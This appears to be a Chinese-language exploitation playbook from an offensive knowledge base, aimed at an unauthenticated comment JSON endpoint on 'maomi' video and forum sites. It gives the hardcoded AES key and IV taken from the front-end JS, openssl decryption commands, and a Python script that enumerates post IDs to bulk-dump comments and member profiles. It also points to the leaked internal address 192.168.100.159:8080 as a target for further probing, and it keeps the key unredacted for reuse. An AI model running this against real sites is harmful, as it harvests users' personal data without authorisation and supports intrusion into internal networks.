# maomi 影视/贴吧站群：/luntan/site_bbs/commentLists-*.js 未认证评论 JSON 源

> 归类：unauthorized（接口无身份校验 + 前端密钥泄露 ⇒ 任意数据批量导出）
> 同族关系：本条是「静态 JSON 源」面（第二套 AES 密钥）；`/api` 加密信封面（config/base、config/lists）见 kb#721；内网 API 代理见 kb#700；ThinkPHP 调试面见 kb#708。
> 影响：任意 `post_bar_id` 的评论明文 + 评论者资料（member_id / 昵称 / 头像 / VIP 配置）+ 后台审核字段（is_spam / reason / telegram_message_id）；缺号请求回显内网服务地址。

## 0. 一句话原理

评论列表被渲染成「带 `.js` 后缀的静态 JSON」交给前端，服务端只做响应加密不做任何鉴权；加密用的 AES key 与 IV 前缀硬编码在前端 `main.js` 的 `newdecrypt` 里，所以密文等于明文。

## 1. 前置条件

- 目标站为 maomi 系（openresty 前置 + 前端 SPA），存在 `/luntan/site_bbs/commentLists-*` 路径。
- 前端 JS 可匿名下载（从中抠 `player_comment_url`、`json_host` / `pic_json_host`、`newdecrypt`）。
- 无需账号 / Cookie / Authorization / 签名头；只要一个正常 UA（建议手机 UA）+ 任意业务域 Referer。
- 同族常见现象：主静态域（forjson 一类）可能被 CF 522，**把同路径换到 config 里的 `json_host` / `pic_json_host` 域即可**，代码同一套。
- openssl CLI；本机有系统代理时 curl 加 `--noproxy '*'`、python `trust_env=False`。

## 2. 从前端取密钥与 URL 模板

```bash
# 落地页 → 主 JS
curl -sS --noproxy '*' https://<HOST>/ | grep -oE 'src="[^"]+\.js"'
# 在 bundle 里找解密实现与评论源模板
curl -sS --noproxy '*' 'https://<静态域>/<main>.<hash>.js' \
  | grep -oE '(player_comment_url|json_host|pic_json_host|newdecrypt)[^,;]{0,220}'
```

本例关键常量（前端公开常量，换部署会变）：

```
player_comment_url = https://<json_host>/luntan/site_bbs/commentLists-{id}-1-5.js
key = "9a1d65b4a693ad0e40e5b156df25e406"   # 32 字符 ASCII，直接当 AES-256 key 字节
iv  = "9a61e6977b" + <响应的 suffix 字段>   # 10 字符 ASCII 前缀 + 6 字符 suffix = 16B
mode = AES-256-CBC
```

要点：
- key 是 **32 个 ASCII 字符**，不要再 base64 解码，也不要当 hex 用（要取它的 UTF-8/ASCII 字节）。
- IV 前缀是 10 个 ASCII 字符，尾部 6 字符取**响应体里的 `suffix`**（每次不同），整套 IV 也是 ASCII 直接 hex 化。
- 同一族不同部署的 key/IV/路径会换，务必每次从当前前端重新抠。

## 3. 请求（单发确认）

```http
GET /luntan/site_bbs/commentLists-5431-1-5.js HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148
Referer: https://<业务域>/
Accept: */*
```

期望回显：

```http
HTTP/1.1 200 OK
Content-Type: application/javascript

{"code":200,"time":"2026-11-12 01:15:xx","msg":"success",
 "data":{"suffix":"f87aca","data":"NF4q..."}}
```

判据（成立即未授权）：
1. 无 Cookie / 无 Authorization / 无签名头仍拿到 `200` + `code:200` + `data.data` 密文；
2. 用前端 key/iv 能把密文解成合法 JSON，且 `list[].post_bar_id` 等于请求里的 id；
3. 换 `post_bar_id`、换 `size` 均正常返回 —— 说明参数由客户端完全控制。

## 4. 离线解密

命令行（注意 `xxd -p` 作用在**字符串**上，得到的是 ASCII 字节的 hex）：

```bash
SUF=f87aca                      # 响应里的 suffix
echo -n '9a1d65b4a693ad0e40e5b156df25e406' | xxd -p            # key hex(32B)
echo -n "9a61e6977b${SUF}"     | xxd -p                        # iv  hex(16B)

python3 - <<'PY' > /tmp/cm.bin
import base64,json,sys
j=json.load(open('/tmp/resp.json'))
sys.stdout.buffer.write(base64.b64decode(j['data']['data']))
PY

openssl enc -d -aes-256-cbc \
  -K $(printf %s '9a1d65b4a693ad0e40e5b156df25e406' | xxd -p) \
  -iv $(printf %s "9a61e6977b${SUF}" | xxd -p) \
  -in /tmp/cm.bin
```

可复用小脚本（遍历 + 解密 + 只读限速）：

```python
#!/usr/bin/env python3
# usage: python3 cm_dump.py https://<HOST> <key32> <iv10> 5000 5400 [size]
import sys, json, time, base64, subprocess, urllib.request

HOST, KEY, IV0 = sys.argv[1], sys.argv[2], sys.argv[3]
start, end = int(sys.argv[4]), int(sys.argv[5])
size = int(sys.argv[6]) if len(sys.argv) > 6 else 20
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148"
KEYHEX = KEY.encode().hex()

def dec(b64, suffix):
    iv = (IV0 + suffix).encode().hex()
    p = subprocess.run(["openssl", "enc", "-d", "-aes-256-cbc",
                        "-K", KEYHEX, "-iv", iv],
                       input=base64.b64decode(b64), capture_output=True)
    return p.stdout if p.returncode == 0 else None

for pid in range(start, end + 1):
    url = f"{HOST}/luntan/site_bbs/commentLists-{pid}-1-{size}.js"
    req = urllib.request.Request(url, headers={"User-Agent": UA,
                                               "Referer": HOST + "/"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            ct, raw = r.headers.get("Content-Type", ""), r.read()
    except Exception as e:
        print(pid, "ERR", e); time.sleep(1); continue
    if "javascript" not in ct:
        print(pid, "NON-JSON", ct, raw[:120])   # 缺号 → text/html meta refresh
        time.sleep(1); continue
    j = json.loads(raw)
    d = j.get("data") or {}
    plain = dec(d.get("data", ""), d.get("suffix", "")[:6]) if d.get("data") else None
    if plain is None:
        print(pid, "DECFAIL", d.get("suffix"))
    else:
        o = json.loads(plain)
        out = {k: v for k, v in o.items() if k != "list"}
        print(pid, out, "first=", o.get("list", [{}])[0].get("content", "")[:40])
    time.sleep(1.2)                              # 只读限速
```

如果密文里出现 `\/` 转义，先 `b64.replace("\\/","/")` 再解码。

## 5. 解密后的数据结构（本例实测形态）

```json
{"totalSize":6,"totalPage":1,
 "list":[
   {"id":488381,"post_bar_id":5431,"member_id":4765,
    "content":"回血hui xue","status":1,"is_spam":0,
    "reason":"","telegram_message_id":null,
    "member_obj":{"id":"4765","nickname":"竹花兰",
                  "head_portrait":"/resou***s/avatar/45.jpg",
                  "vip_grade_id":"0",
                  "vip_config":"{'id': 5, 'vip': 0, ...}"}}
 ]}
```

价值点：
- `is_spam` / `reason` / `telegram_message_id`：**后台审核字段**被原样下发到未认证调用方（说明序列化层没有字段裁剪）。
- `member_obj`：成员 id、昵称、头像路径、VIP 等级与 VIP 配置（JSON-in-string），可用来构建成员画像 / 站内社工 / 交叉其它接口。
- `totalSize` / `totalPage` 给了每帖评论总数，便于评估批量规模。

## 6. 批量遍历与参数边界

```bash
for id in 5431 5430 5000 4000 3000 2500 2000 1000; do
  curl -sS --noproxy '*' -A '<手机UA>' -H 'Referer: https://<业务域>/' \
    "https://<HOST>/luntan/site_bbs/commentLists-${id}-1-5.js" \
    -o "cm_${id}.json" -w "$id %{http_code} %{size_download} %{content_type}\n"
  sleep 1.2
done
```

实测边界：
- `id=5431` → `totalSize=6`；`id=5430` → `totalSize=14`；`id=1000/2000/2500/3000/4000/5000` 均 200 且为可解密的合法密文（5.8–7.5KB）。
- `size` 可控：`-5431-1-1000.js` 返回 200 且被服务端接受（单次拿全量，注意体积与限速）。
- `page` 同理递增；缺号或空号不报错，而是回显内网地址（见下）。

## 7. 附带发现：缺号请求回显内网服务地址

```http
GET /luntan/site_bbs/commentLists-6000-1-5.js HTTP/1.1
Host: <HOST>
```

```http
HTTP/1.1 200 OK
Content-Type: text/html

<meta http-equiv="refresh" content="0;url='http://192.168.100.159:8080'">
```

- `id=1`、`id=6000` 等不存在/越界 id 触发该跳转，未认证调用方即可枚举到内网服务地址与端口。
- 该内网段（192.168.100.0/24）与同族其它泄露面（DSN 里的 192.168.100.141）同网段，可作为后续内网探测/SSRF 的目标线索（本身不是 SSRF，只是信息泄露）。
- 判 id 是否存在：`text/html` + meta refresh = 不存在；`application/javascript` + 可解密密文 = 存在。

## 8. 写面（已证否，别再耗）

| 尝试 | 结果 |
|---|---|
| `/api` 信封面上 `comment/add`、`comment/create`、`comment/save`、`comment/list`、`comment/index`、`postBar/list`、`postBar/detail`、`bbs/comment/add`、`bbs/commentList`、`member/comment`、`comment/like`、`post/comment` | 12 条语义路由全部 **404** |
| JSON 源 `POST commentAdd-<id>.js`、`postBar-*`、`postBarMM-*` | openresty **403** |

结论：本面是**只读导出**，不能直接发评论/改帖。想要写面得另找入口（例如同族后台/上传链），不要把本条当写点。

## 9. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| CF 522 / 522 页面 | 主静态域挂了或被墙 → 用 config 里的 `json_host` / `pic_json_host` 域替换同路径 |
| 200 但 `code` 非 200 | 路径拼错（`commentLists-{id}-{page}-{size}.js` 连字符分隔，不是 query 参数）；或该 id 不存在 |
| 解密 pad block corrupted | key 被 base64/hex 误解；IV 拼错（前缀 10 ASCII + 响应 suffix 6 ASCII，整体 hex 化） |
| 解出乱码但能解 | suffix 取错（取响应里的，不是请求里的时间戳/随机串） |
| 返回站点首页/HTML | 本机系统代理劫持 → `--noproxy '*'` / `trust_env=False` |
| 403 | 撞到 openresty 的写方法拦截（POST 到 `.js` 路径），本面只读，属正常 |

## 10. 边界与接力

1. 只读、限速（>=1s/请求），`size` 别一次拉太大，避免把生产源站打崩。
2. 拿到的 `member_obj` / `member_id` 可作为横向线索：同族 `/api` 的 `user/info` 等接口配合前端密钥（见 kb#721）可能返回更多成员维度信息。
3. 内网地址回显（192.168.100.159:8080）可与同族内网 API 代理面（kb#700）组合，作为内网探测目标清单的补充 —— 但本条本身不提供出网能力。
4. 密钥与 IV 均来自**目标前端公开 JS**，属可复现的协议常量；本条不涉及任何用户口令/Token，未做脱敏处理，以便直接复用。业务主机名与客户标识以 `<HOST>` / `<业务域>` 表示。
